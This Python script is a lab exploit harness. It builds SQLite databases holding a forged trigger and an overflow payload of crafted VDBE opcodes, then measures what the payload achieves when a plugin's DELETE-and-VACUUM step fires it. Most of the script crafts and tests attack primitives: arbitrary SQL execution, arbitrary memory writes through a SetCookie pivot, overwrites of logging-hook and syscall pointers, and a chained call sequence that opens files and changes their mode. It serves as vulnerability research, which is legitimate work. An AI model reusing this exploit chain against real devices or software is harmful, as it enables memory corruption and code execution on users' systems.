#!/usr/bin/env python3
"""exp_trig2.py - trig2-lab experiments (lab only, Linux x86_64, SQLite 3.54.0).

Context: agents/kvs-reopen-lab proved that a forged TRIGGER row on kvs_value
survives `VACUUM main INTO` and that the plugin's second SQL (DELETE ...;
vacuum; on the READWRITE copy) fires it -> fce5d43893 overflow -> the 901-byte
payload executes in the 2nd time (RW connection, inside the DELETE trigger).

This script measures what that 2nd-time execution allows:
  part 1  SQLCASE   OP_SqlExec(p4=xz_fake_leaf) on the RW connection, inside
                    the DELETE trigger: rc of sqlite3_exec (NBSQLEXEC), plugin
                    sqlite3_exec rc, effects on the copy, x.db creation.
  part 2  SC_*      OP_SetCookie in the 2nd time: P1=0 (main), P1=1 (temp),
                    P1=2 (vacuum_db - out of range in a plain DELETE?), and the
                    P1=0 low32 pivot of MemPage.aData (canary XZ_PIVOT_LOW).
  part 3  HOOK_*    lab hooks installed by the driver (TRIG_HOOKS=1):
                    xSqllog fired by OP_SqlExec("SELECT 1") in the 2nd time,
                    xLog fired by OP_Halt p1=11 p2=2, controls.
  part 4  END0/H11  payload ending cleanly (Halt p1=0) vs error (Halt p1=11):
                    plugin rc, copy state, repeat x5.
  part 5  CHAIN_*   (only with the brk allocator build, heap high32 == binary
                    high32): full real-R fd chain via SetCookie in the 2nd time.

Usage: python3 exp_trig2.py [all|sql|sc|hook|end|chain|name ...]
"""
import itertools
import json
import os
import re
import shutil
import stat
import struct
import subprocess
import sys

HERE = os.path.dirname(os.path.abspath(__file__))
sys.path.insert(0, HERE)
import gen_kvs, gen_pw, mkprog  # noqa: E402

WORK = os.environ.get('WORK', '/tmp/trig2-lab')
SIM = os.path.join(WORK, os.environ.get('SIMNAME', 'sim_trig'))
LOGS = os.path.join(HERE, 'logs')
PLUGIN_SQL = ("delete from kvs_value where domain not in ('com.apple.itunesstored', "
              "'com.apple.mobile.iTunes.store'); vacuum;")
TRIG = ("CREATE TRIGGER trg_del AFTER DELETE ON kvs_value BEGIN "
        "INSERT INTO trg_out SELECT count(*) FROM n CROSS JOIN ty('a*') AS y "
        "CROSS JOIN tx('c0 : a') AS x; END")

BASE_TABLES = None  # filled on first inspect


def bswap32(v):
    return int.from_bytes((v & 0xffffffff).to_bytes(4, 'big'), 'little')


def sym(name, sim=None):
    out = subprocess.run(['nm', sim or SIM], capture_output=True, text=True).stdout
    for l in out.splitlines():
        p = l.split()
        if len(p) == 3 and p[2] == name:
            return int(p[0], 16)
    raise SystemExit('%s not found in %s' % (name, sim or SIM))


def probe(sim=None):
    p = subprocess.run([sim or SIM, 'probe'], capture_output=True, text=True, timeout=30)
    assert p.returncode == 0, p.stderr
    d = {}
    for tok in p.stdout.split():
        if '=' in tok:
            k, v = tok.split('=', 1)
            d[k] = int(v, 16)
    return d


# ------------------------------------------------------------------ payloads
def ops_halt(p1=0, p2=0):
    return [mkprog.op('Halt', p1=p1, p2=p2)]


def ops_sql(leaf, sql=True):
    return [mkprog.op('SqlExec', p1=1, p2=0, p3=0, p4type=mkprog.P4_STATIC, p4=leaf),
            mkprog.op('Halt')]


def ops_setcookie(dbidx, pairs, tail=None):
    """pairs = (idx, p3): p3 is the RAW SetCookie P3 operand; sqlite3BtreeUpdateMeta
    writes it 4-byte big-endian (put4byte), so a memory dword D (little-endian
    field, e.g. MemPage.aData low32) needs p3=bswap32(D), and a big-endian DB
    header value V (user_version) needs p3=V."""
    ops = [mkprog.op('SetCookie', p1=dbidx, p2=idx, p3=p3) for idx, p3 in pairs]
    ops += tail if tail is not None else [mkprog.op('Halt')]
    return ops


# ------------------------------------------------------------------ sim runs
def run_sim(args, errfile, env_extra=None, sim=None):
    env = dict(os.environ)
    env.pop('NB_DBG', None)
    if env_extra:
        env.update(env_extra)
    with open(errfile, 'w') as ef:
        return subprocess.run([sim or SIM] + args, stdout=subprocess.PIPE, stderr=ef,
                              text=True, env=env, timeout=300, cwd=WORK)


def trace_stats(errfile):
    hist = {}
    nbexec = 0
    over901 = 0
    with open(errfile, errors='replace') as f:
        prev = None
        for line in f:
            if line.startswith('NBX18 '):
                m = re.search(r'op=(\d+)', line)
                if m:
                    op = int(m.group(1))
                    hist[op] = hist.get(op, 0) + 1
            elif line.startswith('NBEXEC'):
                nbexec += 1
                prev = line
            elif line.startswith('  xop0') and prev is not None and 'nOp=18' in prev:
                m = re.search(r'op=(\d+)', line)
                if m:
                    op = int(m.group(1))
                    hist[op] = hist.get(op, 0) + 1
                prev = line if line.startswith('NBEXEC') else None
            if 'beyond_block=901' in line:
                over901 += 1
    corr = {k: v for k, v in hist.items() if k != 8}
    return {'nbexec': nbexec, 'hist18': hist, 'corr': corr, 'over901': over901}


RE_SQLEXEC = re.compile(r'^NBSQLEXEC depth=(\d+) rc=(-?\d+) ext=(-?\d+) err=(.*?) sql=(.*)$')
RE_SETCOOKIE = re.compile(r'^NBSETCOOKIE (.*)$')
RE_PLUGIN_RC = re.compile(r'reopen_rw: sqlite3_exec\(.*\) rc=(-?\d+) extended=(-?\d+) err=(.*)$')


def parse_err(errfile):
    d = {'sqlexec': [], 'setcookie': [], 'sqllog': [], 'xlog': [], 'segv': [], 'pivot': [],
         'sqllog_trace': [], 'R': [], 'Rret': [], 'C': [], 'open2': [], 'close': [],
         'chmod': [], 'ftrunc': [], 'unixclose': [], 'call': [], 'tsum': []}
    with open(errfile, errors='replace') as f:
        for line in f:
            line = line.rstrip('\n')
            if line.startswith('NBSQLEXEC'):
                m = RE_SQLEXEC.match(line)
                if m:
                    d['sqlexec'].append({'depth': int(m.group(1)), 'rc': int(m.group(2)),
                                         'ext': int(m.group(3)), 'err': m.group(4), 'sql': m.group(5)})
            elif line.startswith('NBSETCOOKIE'):
                d['setcookie'].append(line)
            elif line.startswith('NBSQL_HOOK'):
                d['sqllog'].append(line)
            elif line.startswith('NBSQL_TRACE'):
                d['sqllog_trace'].append(line)
            elif line.startswith('NBXLOG_TARGET'):
                d['xlog'].append(line)
            elif line.startswith('NBSEGV '):
                d['segv'].append(line)
            elif line.startswith('XZ_PIVOT_VALUE') or line.startswith('XZ_PIVOT_AFTER_SEGV'):
                d['pivot'].append(line)
            elif line.startswith('NBRR_R '):
                d['R'].append(line)
            elif line.startswith('NBRR_R_RET'):
                d['Rret'].append(line)
            elif line.startswith('NBRR_C '):
                d['C'].append(line)
            elif line.startswith('NBFC_OPEN2'):
                d['open2'].append(line)
            elif line.startswith('NBFC_CLOSE'):
                d['close'].append(line)
            elif line.startswith('NBFC_FCHMOD'):
                d['chmod'].append(line)
            elif line.startswith('NBFC_FTRUNC'):
                d['ftrunc'].append(line)
            elif line.startswith('NBXSC_UNIXCLOSE T'):
                d['unixclose'].append(line)
            elif line.startswith('NBXSC_CALL'):
                d['call'].append(line)
            elif line.startswith('NBTR_SUMMARY'):
                d['tsum'].append(line)
    return d


def inspect_db(path):
    import sqlite3
    d = {'ok': False}
    try:
        c = sqlite3.connect(path)
        d['tables'] = sorted(r[0] for r in c.execute(
            "select name from sqlite_schema where type in ('table','view')"))
        d['has_trigger'] = any(r[0] == 'trg_del' for r in c.execute(
            "select name from sqlite_schema where type='trigger'"))
        try:
            d['trg_out'] = c.execute('select * from trg_out').fetchall()
        except Exception as e:
            d['trg_out'] = 'ERR:%s' % e
        try:
            d['kvs'] = c.execute('select domain,key from kvs_value order by key').fetchall()
        except Exception as e:
            d['kvs'] = 'ERR:%s' % e
        try:
            d['user_version'] = c.execute('pragma user_version').fetchone()[0]
        except Exception as e:
            d['user_version'] = 'ERR:%s' % e
        try:
            d['integrity'] = c.execute('pragma integrity_check').fetchone()[0]
        except Exception as e:
            d['integrity'] = 'ERR:%s' % e
        c.close()
        d['ok'] = True
    except Exception as e:
        d['err'] = '%s: %s' % (type(e).__name__, e)
    try:
        raw = open(path, 'rb').read(100)
        d['page1_hex'] = raw.hex()
        d['hdr36'] = struct.unpack('>I', raw[36:40])[0]
        d['hdr40'] = struct.unpack('>I', raw[40:44])[0]
        d['hdr60'] = struct.unpack('>I', raw[60:64])[0]
    except Exception:
        pass
    return d


# ------------------------------------------------------------------ main case
def clean_files():
    for n in ('x.db', 'x.db-journal', 'x.db-wal', 'sql.bin'):
        try:
            os.remove(os.path.join(WORK, n))
        except FileNotFoundError:
            pass


def case(name, ops, sqlstr=None, run_env=None, reopen_env=None, keep_rw=False, sim=None):
    global BASE_TABLES
    os.makedirs(LOGS, exist_ok=True)
    clean_files()
    pa = {'leaf': sym('xz_fake_leaf', sim)}
    pay = mkprog.make_payload(ops)
    okfr, est, _ = mkprog.check_framing(pay)
    db = os.path.join(WORK, name + '.db')
    outdb = os.path.join(WORK, 'o' + name + '.db')
    rw = os.path.join(WORK, 'r' + name + '.db')
    gen_kvs.build(db, pay, 42, 1016, trap='none', trigger_sql=TRIG)
    envx = dict(run_env or {})
    if sqlstr is not None:
        open(os.path.join(WORK, 'sql.bin'), 'wb').write(sqlstr.encode() + b'\x00')
        envx['XZ_FAKE_FILE'] = os.path.join(WORK, 'sql.bin')
    err1 = os.path.join(WORK, name + '.run.err')
    p1 = run_sim(['run', db, outdb], err1, envx, sim=sim)
    res = {'name': name, 'framing': okfr, 'run_rc': p1.returncode,
           'run_out': p1.stdout.strip(), 'copy': os.path.exists(outdb)}
    if not res['copy']:
        res['reopen'] = None
        return res
    shutil.copy(outdb, rw)
    envr = dict(envx)
    envr.update(reopen_env or {})
    envr.setdefault('NB_DBG', 'count')
    err2 = os.path.join(WORK, name + '.reopen.err')
    p2 = run_sim(['reopen', rw, PLUGIN_SQL], err2, envr, sim=sim)
    res['reopen_exit'] = p2.returncode
    res['reopen_out'] = p2.stdout.strip()
    m = RE_PLUGIN_RC.search(p2.stdout)
    res['plugin_rc'] = int(m.group(1)) if m else None
    res['plugin_err'] = m.group(3) if m else None
    res['parsed'] = parse_err(err2)
    res['trace'] = trace_stats(err2)
    res['db'] = inspect_db(rw)
    if not res['db'].get('ok'):
        res['db_err'] = res['db'].get('err')
    res['xdb'] = os.path.exists(os.path.join(WORK, 'x.db'))
    res['xdb_size'] = os.path.getsize(os.path.join(WORK, 'x.db')) if res['xdb'] else 0
    if BASE_TABLES is None and res['db'].get('ok'):
        BASE_TABLES = set(res['db']['tables'])
    if BASE_TABLES is not None and res['db'].get('ok'):
        res['extra_tables'] = sorted(set(res['db']['tables']) - BASE_TABLES)
    else:
        res['extra_tables'] = []
    if not keep_rw:
        for f in (rw, db, outdb):
            try:
                os.remove(f)
            except FileNotFoundError:
                pass
        for f in (err1, err2):
            try:
                if os.path.getsize(f) > 8 * 1024 * 1024:
                    os.remove(f)
            except OSError:
                pass
    return res


def summarize(res, note=''):
    if not res['copy'] or res.get('reopen_exit') is None:
        print('== %-18s run_rc=%s copy=%s %s' % (res['name'], res['run_rc'], res['copy'], note))
        return
    pr = res['parsed']
    db = res['db']
    se = '; '.join('%d:%s' % (x['rc'], (x['err'] or '')[:40]) for x in pr['sqlexec'][:2]) or '-'
    print('== %-18s framing=%s plugin_rc=%s exit=%s segv=%d sqlexec=[%s]' %
          (res['name'], res['framing'], res['plugin_rc'], res['reopen_exit'], len(pr['segv']), se))
    print('   trace: hist18_corr=%s over901=%d nbexec=%d' %
          (res['trace']['corr'], res['trace']['over901'], res['trace']['nbexec']))
    if db.get('ok'):
        print('   copy : tables_extra=%s trigger=%s trg_out=%s kvs=%s uv=%s hdr36=%08x hdr60=%08x' %
              (res['extra_tables'], db.get('has_trigger'), db.get('trg_out'), db.get('kvs'),
               db.get('user_version'), db.get('hdr36', 0), db.get('hdr60', 0)))
    else:
        print('   copy : INSPECT FAIL %s' % db.get('err'))
    if res['xdb']:
        print('   x.db : exists size=%d' % res['xdb_size'])
    for l in pr['setcookie'][:2]:
        print('   ' + l[:220])
    for l in pr['pivot'][:4]:
        print('   ' + l[:160])
    for l in pr['xlog'][:4]:
        print('   ' + l[:220])
    if note:
        print('   ' + note)


# ------------------------------------------------------------------ part 1
SQL_CASES = [
    ('sq_sel', 'SELECT 1'),
    ('sq_ins', 'INSERT INTO trg_out VALUES(7)'),
    ('sq_del', 'DELETE FROM trg_out'),
    ('sq_upd', 'UPDATE trg_out SET x=1'),
    ('sq_ctmp', 'CREATE TEMP TABLE t(a)'),
    ('sq_cre', 'CREATE TABLE t2(a)'),
    ('sq_creif', 'CREATE TABLE IF NOT EXISTS zz(a)'),
    ('sq_cidx', 'CREATE INDEX ix ON trg_out(x)'),
    ('sq_att', "ATTACH 'x.db' AS z"),
    ('sq_attcre', "ATTACH 'x.db' AS z; CREATE TABLE z.t(a)"),
    ('sq_uv', 'PRAGMA user_version=7'),
    ('sq_jm', 'PRAGMA journal_mode=delete'),
    ('sq_drop', 'DROP TABLE trg_out'),
    ('sq_droptrig', 'DROP TRIGGER trg_del'),
    ('sq_vac', 'VACUUM'),
    ('sq_vacinto', "VACUUM INTO 'x.db'"),
    ('sq_reind', 'REINDEX'),
    ('sq_multi', 'SELECT 1; INSERT INTO trg_out VALUES(8)'),
    ('sq_savep', 'SAVEPOINT a'),
]


def part_sql(sel):
    out = []
    pa = probe()
    for nm, sql in SQL_CASES:
        if sel and nm not in sel:
            continue
        r = case(nm, ops_sql(pa['LEAF']), sqlstr=sql, reopen_env={'NB_SQLEXEC': '1'})
        summarize(r)
        out.append(r)
    return out


# ------------------------------------------------------------------ part 2
def part_sc(sel):
    out = []
    pa = probe()
    p2a = 301
    tests = [
        ('sc_halt', ops_halt(), 'control: no SetCookie'),
        ('sc_p0_uv', ops_setcookie(0, [(6, 7)]), 'P1=0 P2=6 (offset 60 = user_version) = 7'),
        ('sc_p0_p2', ops_setcookie(0, [(2, 0x11223344)]), 'P1=0 P2=2 (offset 44)'),
        ('sc_p0_p0', ops_setcookie(0, [(0, 0x11223344)]), 'P1=0 P2=0 (offset 36)'),
        ('sc_p1_uv', ops_setcookie(1, [(6, 7)]), 'P1=1 (temp db) P2=6'),
        ('sc_p2_0', ops_setcookie(2, [(0, 0x11223344)]), 'P1=2 (vacuum_db) in a DELETE'),
        ('sc_pivot', ops_setcookie(0, [(p2a, 0xDCFFFF3F), (0, 0xBEBAFECA)]),
         'P1=0 P2=301 pivot aData->canary, P2=0 write 0xCAFEBABE (mem)'),
        ('sc_pivot_uv', ops_setcookie(0, [(p2a, 0xDCFFFF3F)]),
         'pivot P1=0 P2=301 only + Halt'),
    ]
    for nm, ops, note in tests:
        if sel and nm not in sel:
            continue
        renv = {'NB_SETCOOKIE': '1'}
        if nm.startswith('sc_pivot'):
            renv['XZ_PIVOT_LOW'] = '40000000'
        r = case(nm, ops, reopen_env=renv)
        summarize(r, note)
        out.append(r)
    return out


# ------------------------------------------------------------------ part 3
def part_hook(sel):
    out = []
    pa = probe()
    tests = [
        ('hk_sel', ops_sql(pa['LEAF']), 'SELECT 1', 'TRIG_HOOKS=1 + OP_SqlExec(SELECT 1)'),
        ('hk_ins', ops_sql(pa['LEAF']), 'INSERT INTO trg_out VALUES(7)', 'TRIG_HOOKS=1 + OP_SqlExec(INSERT)'),
        ('hk_halt11', ops_halt(11, 2), None, 'TRIG_HOOKS=1 + Halt p1=11 p2=2 (-> xLog)'),
        ('hk_ctrl', ops_halt(0, 0), None, 'TRIG_HOOKS=1 + Halt p1=0 (control)'),
        ('hk_no', ops_halt(11, 2), None, 'no hooks + Halt p1=11 p2=2 (control)'),
    ]
    for nm, ops, sqlstr, note in tests:
        if sel and nm not in sel:
            continue
        renv = {'NB_SQLEXEC': '1', 'NB_SQLLOG_TRACE': '1'}
        if nm != 'hk_no':
            renv['TRIG_HOOKS'] = '1'
        r = case(nm, ops, sqlstr=sqlstr, reopen_env=renv)
        summarize(r, note)
        pr = r.get('parsed', {})
        sel_hooks = [l for l in pr.get('sqllog', []) if 'SELECT 1' in l]
        print('   hooks: sqllog_total=%d sqllog_SELECT1=%d xlog_total=%d' %
              (len(pr.get('sqllog', [])), len(sel_hooks), len(pr.get('xlog', []))))
        for l in sel_hooks[:1]:
            print('   ' + l[:220])
        out.append(r)
    return out


# ------------------------------------------------------------------ part 4
def part_end(sel):
    out = []
    tests = [('end0', ops_halt(0, 0)), ('end11', ops_halt(11, 2))]
    for nm, ops in tests:
        if sel and nm not in sel:
            continue
        for i in range(5 if not sel else 1):
            name = '%s_%02d' % (nm, i)
            r = case(name, ops, reopen_env={'NB_SQLEXEC': '1'})
            if (not sel) or i == 0:
                summarize(r, 'Halt p1=%d p2=%d' % (ops[0][4], ops[0][8]))
            out.append(r)
    return out


# ------------------------------------------------------------------ part 5
def ops_chain_RC_T(pa, fn2):
    """Payload RC_T (vrai R, cf. agents/realr-chain-lab) pour le 2e temps :
    SetCookie P1=0 (main) : pivot P2=301 -> aData low32 = T-36, puis 1 SetCookie
    par dword ecrit (xSqllog=S(R), pSqllogArg=A0, [A0+0x10]=S(C),
    [A0+0x20]=chemin, [A0+0x28]=S(open2), [A0+0x30]=flags, pLogArg=A0-0x48,
    slot aSyscall.munmap=S(fn2), xLog=S(T)).  Puis SqlExec("SELECT 1") et
    Halt p1=11 p2=2 (2 sqlite3_log -> xLog).  12 opcodes labo (32-bit)."""
    T = pa['XLOG']; A0 = pa['A0']; leaf = pa['LEAF']; P = A0 - 0x48
    writes = [
        (pa['XSQLLOG'], pa['DISPRREAL']),
        (pa['PSQLLOGARG'], A0),
        (A0 + 0x10, pa['DISPC']),
        (A0 + 0x20, leaf),
        (A0 + 0x28, pa['OPEN2']),
        (A0 + 0x30, 0x242),
        (pa['PLOGARG'], P),
        (pa['MUNMAPSLOT'], fn2),
        (T, pa['UNIXCLOSE']),
    ]
    ops = [mkprog.op('SetCookie', p1=0, p2=301, p3=bswap32((T - 36) & 0xffffffff))]
    for D, val in writes:
        assert (D - T) % 4 == 0, (hex(D), hex(T))
        idx = (D - T) // 4
        assert -0x80000000 <= idx <= 0x7fffffff, (hex(D), idx)
        ops.append(mkprog.op('SetCookie', p1=0, p2=idx, p3=bswap32(val)))
    ops.append(mkprog.op('SqlExec', p1=1, p2=0, p3=0, p4type=mkprog.P4_STATIC, p4=leaf))
    ops.append(mkprog.op('Halt', p1=11, p2=2))
    return ops


CHAIN_CASES = [('chain_close', 'close'), ('chain_fchmod', 'fchmod')]


def part_chain(sel):
    out = []
    simb = os.path.join(WORK, 'sim_trig_brk')
    pa = probe(simb)
    for nm, fn2 in CHAIN_CASES:
        if sel and nm not in sel:
            continue
        clean_files()
        try:
            os.remove(os.path.join(WORK, 'SELECT 1'))
        except FileNotFoundError:
            pass
        ops = ops_chain_RC_T(pa, pa[fn2.upper()])
        r = case(nm, ops, sqlstr='SELECT 1', reopen_env={'NB_SQLEXEC': '1'},
                 sim=simb)
        f = os.path.join(WORK, 'SELECT 1')
        r['file_exists'] = os.path.exists(f)
        r['file_size'] = os.path.getsize(f) if r['file_exists'] else None
        r['file_mode'] = stat.S_IMODE(os.stat(f).st_mode) if r['file_exists'] else None
        r['pa'] = {'DISPC': pa['DISPC'], 'OPEN2': pa['OPEN2'], 'fn2': fn2}
        r['ops_n'] = len(ops)
        summarize(r)
        pr = r.get('parsed', {})
        print('   chain: R=%d C=%d open2=%d fn2=%d fd_cap=%s unixclose=%d calls=%d segv=%d' %
              (len(pr.get('R', [])), len(pr.get('C', [])), len(pr.get('open2', [])),
               len(pr.get('close', [])) + len(pr.get('chmod', [])),
               any('stored [p+0x20]=0x000000000000000' in l for l in pr.get('Rret', [])),
               len(pr.get('unixclose', [])), len(pr.get('call', [])), len(pr.get('segv', []))))
        print('   file "SELECT 1": exists=%s size=%s mode=%s (DISPC&0777=%s)' %
              (r['file_exists'], r['file_size'],
               oct(r['file_mode']) if r['file_mode'] is not None else None,
               oct(pa['DISPC'] & 0o777)))
        if pr.get('tsum'):
            print('   ' + pr['tsum'][-1][:220])
        try:
            os.remove(f)
        except FileNotFoundError:
            pass
        out.append(r)
    return out


# ------------------------------------------------------------------ verdicts
def norm_trg(x):
    if isinstance(x, list):
        return [list(r) if isinstance(r, (list, tuple)) else r for r in x]
    return x


def verdict(r):
    n = r['name']
    base = re.sub(r'_\d\d$', '', n)
    if not r.get('copy'):
        return False, 'no copy'
    if r.get('reopen_exit') is None:
        return False, 'no reopen'
    pr = r.get('parsed', {})
    db = r.get('db', {})
    tr = norm_trg(db.get('trg_out'))
    kvs = db.get('kvs')
    kvs2 = isinstance(kvs, list) and len(kvs) == 2
    kvs4 = isinstance(kvs, list) and len(kvs) == 4
    exc = [x.get('err', '') for x in pr.get('sqlexec', [])]
    prc = r.get('plugin_rc')
    segv = len(pr.get('segv', []))
    uv = db.get('user_version')
    piv = pr.get('pivot', [])
    R = len(pr.get('R', [])); C = len(pr.get('C', [])); op2 = len(pr.get('open2', []))
    fdcap = any('stored [p+0x20]=0x000000000000000' in l for l in pr.get('Rret', []))
    fncalls = len(pr.get('close', [])) + len(pr.get('chmod', []))
    if base == 'sq_sel':      ok = prc == 0 and tr == [[381], [381]]
    elif base == 'sq_ins':    ok = prc == 0 and [7] in (tr or [])
    elif base == 'sq_del':    ok = prc == 0 and tr == [[381]]
    elif base == 'sq_upd':    ok = prc == 0 and [1] in (tr or [])
    elif base == 'sq_ctmp':   ok = prc == 4 and kvs4
    elif base == 'sq_cre':    ok = prc == 1 and any('already exists' in e for e in exc)
    elif base == 'sq_creif':  ok = prc == 0 and 'zz' in r.get('extra_tables', [])
    elif base == 'sq_cidx':   ok = prc == 1
    elif base == 'sq_att':    ok = prc == 14
    elif base == 'sq_attcre': ok = prc == 14
    elif base == 'sq_uv':     ok = prc == 0 and uv == 7
    elif base == 'sq_jm':     ok = prc == 0
    elif base == 'sq_drop':   ok = prc == 6
    elif base == 'sq_droptrig': ok = prc == 1
    elif base == 'sq_vac':    ok = prc == 1
    elif base == 'sq_vacinto': ok = prc == 1
    elif base == 'sq_reind':  ok = prc == 0
    elif base == 'sq_multi':  ok = prc == 0 and [8] in (tr or [])
    elif base == 'sq_savep':  ok = prc == 5
    elif base == 'sc_halt':   ok = prc == 0
    elif base == 'sc_p0_uv':  ok = prc == 0 and uv == 7
    elif base == 'sc_p0_p2':  ok = prc == 0
    elif base == 'sc_p0_p0':  ok = prc == 0
    elif base == 'sc_p1_uv':  ok = segv == 1
    elif base == 'sc_p2_0':   ok = segv == 1
    elif base == 'sc_pivot':  ok = any('XZ_PIVOT_VALUE=cafebabe' in l for l in piv)
    # pivot seul (P2=301) : la canary reste intacte ; aData reste redirige -> rc=11
    elif base == 'sc_pivot_uv': ok = prc == 11 and any('XZ_PIVOT_VALUE=11111111' in l for l in piv)
    elif base == 'hk_sel':    ok = prc == 0 and any('SELECT 1' in l for l in pr.get('sqllog', []))
    elif base == 'hk_ins':    ok = prc == 0 and [7] in (tr or [])
    elif base == 'hk_halt11': ok = prc == 11 and len(pr.get('xlog', [])) >= 1
    elif base == 'hk_ctrl':   ok = prc == 0 and len(pr.get('xlog', [])) == 0
    elif base == 'hk_no':     ok = prc == 11 and len(pr.get('xlog', [])) == 0
    elif base == 'end0':      ok = prc == 0 and db.get('has_trigger') and kvs2 and tr == [[381], [381]]
    elif base == 'end11':     ok = prc == 11 and kvs4 and tr == [] and db.get('has_trigger')
    elif base == 'chain_close':
        # le SIGSEGV final (2e appel de R apres la zeroisation de A0 par T) est
        # le comportement attendu, identique a agents/realr-chain-lab.
        ok = (R >= 1 and C >= 1 and op2 >= 1 and fdcap
              and len(pr.get('close', [])) >= 1 and r.get('file_exists') and r.get('file_size') == 0)
    elif base == 'chain_fchmod':
        pa = r.get('pa', {})
        ok = (R >= 1 and C >= 1 and op2 >= 1 and fdcap
              and len(pr.get('chmod', [])) >= 1 and r.get('file_exists')
              and r.get('file_mode') is not None
              and (r['file_mode'] & 0o777) == (pa.get('DISPC', 0) & 0o777))
    else: ok = False
    return ok, ('PASS' if ok else 'FAIL')


# ------------------------------------------------------------------ main
def compact(r):
    """JSONL sans les grosses listes de traces (garde les compteurs utiles)."""
    pr = r.get('parsed', {})
    return {
        'name': r['name'], 'framing': r.get('framing'), 'run_rc': r.get('run_rc'),
        'copy': r.get('copy'), 'plugin_rc': r.get('plugin_rc'), 'plugin_err': r.get('plugin_err'),
        'reopen_exit': r.get('reopen_exit'), 'trace': r.get('trace'), 'extra_tables': r.get('extra_tables'),
        'db': {k: r.get('db', {}).get(k) for k in ('has_trigger', 'trg_out', 'kvs', 'user_version',
                                                    'hdr36', 'hdr40', 'hdr60', 'integrity')},
        'xdb': r.get('xdb'), 'xdb_size': r.get('xdb_size'),
        'file_exists': r.get('file_exists'), 'file_size': r.get('file_size'), 'file_mode': r.get('file_mode'),
        'sqlexec': pr.get('sqlexec', []),
        'counts': {k: len(pr.get(k, [])) for k in ('R', 'Rret', 'C', 'open2', 'close', 'chmod', 'ftrunc',
                                                   'unixclose', 'call', 'sqllog', 'xlog', 'segv', 'setcookie')},
        'pivot': pr.get('pivot', [])[:4],
        'xlog': pr.get('xlog', [])[:4],
        'sqllog_select1': sum(1 for l in pr.get('sqllog', []) if 'SELECT 1' in l),
        'tsum': pr.get('tsum', [])[-1:],
    }


def main(argv):
    os.makedirs(LOGS, exist_ok=True)
    what = argv[1:] or ['all']
    do_all = 'all' in what
    res = []
    sel_sql = None if (do_all or 'sql' in what) else [x for x in what if x.startswith('sq_')]
    if do_all or 'sql' in what or sel_sql:
        res += part_sql(sel_sql)
    sel_sc = None if (do_all or 'sc' in what) else [x for x in what if x.startswith('sc_')]
    if do_all or 'sc' in what or sel_sc:
        res += part_sc(sel_sc)
    sel_hk = None if (do_all or 'hook' in what) else [x for x in what if x.startswith('hk_')]
    if do_all or 'hook' in what or sel_hk:
        res += part_hook(sel_hk)
    sel_end = None if (do_all or 'end' in what) else [x for x in what if x.startswith('end')]
    if do_all or 'end' in what or sel_end:
        res += part_end(sel_end)
    sel_ch = None if (do_all or 'chain' in what) else [x for x in what if x.startswith('chain_')]
    if do_all or 'chain' in what or sel_ch:
        res += part_chain(sel_ch)
    tag = 'all' if do_all else 'part'
    with open(os.path.join(LOGS, 'exp_trig2_%s.jsonl' % tag), 'w') as f:
        for r in res:
            f.write(json.dumps(compact(r), default=str) + '\n')
    allok = True
    lines = []
    for r in res:
        ok, lab = verdict(r)
        allok = allok and ok
        lines.append('%-12s %s' % (r['name'], lab))
    summ = 'VERDICTS %d/%d PASS' % (sum(1 for l in lines if l.endswith('PASS')), len(lines))
    print(summ)
    with open(os.path.join(LOGS, 'verdicts_%s.txt' % tag), 'w') as f:
        f.write('\n'.join(lines) + '\n' + summ + '\n')
    print('DONE %d cases' % len(res))
    return 0 if allok else 1


if __name__ == '__main__':
    sys.exit(main(sys.argv))
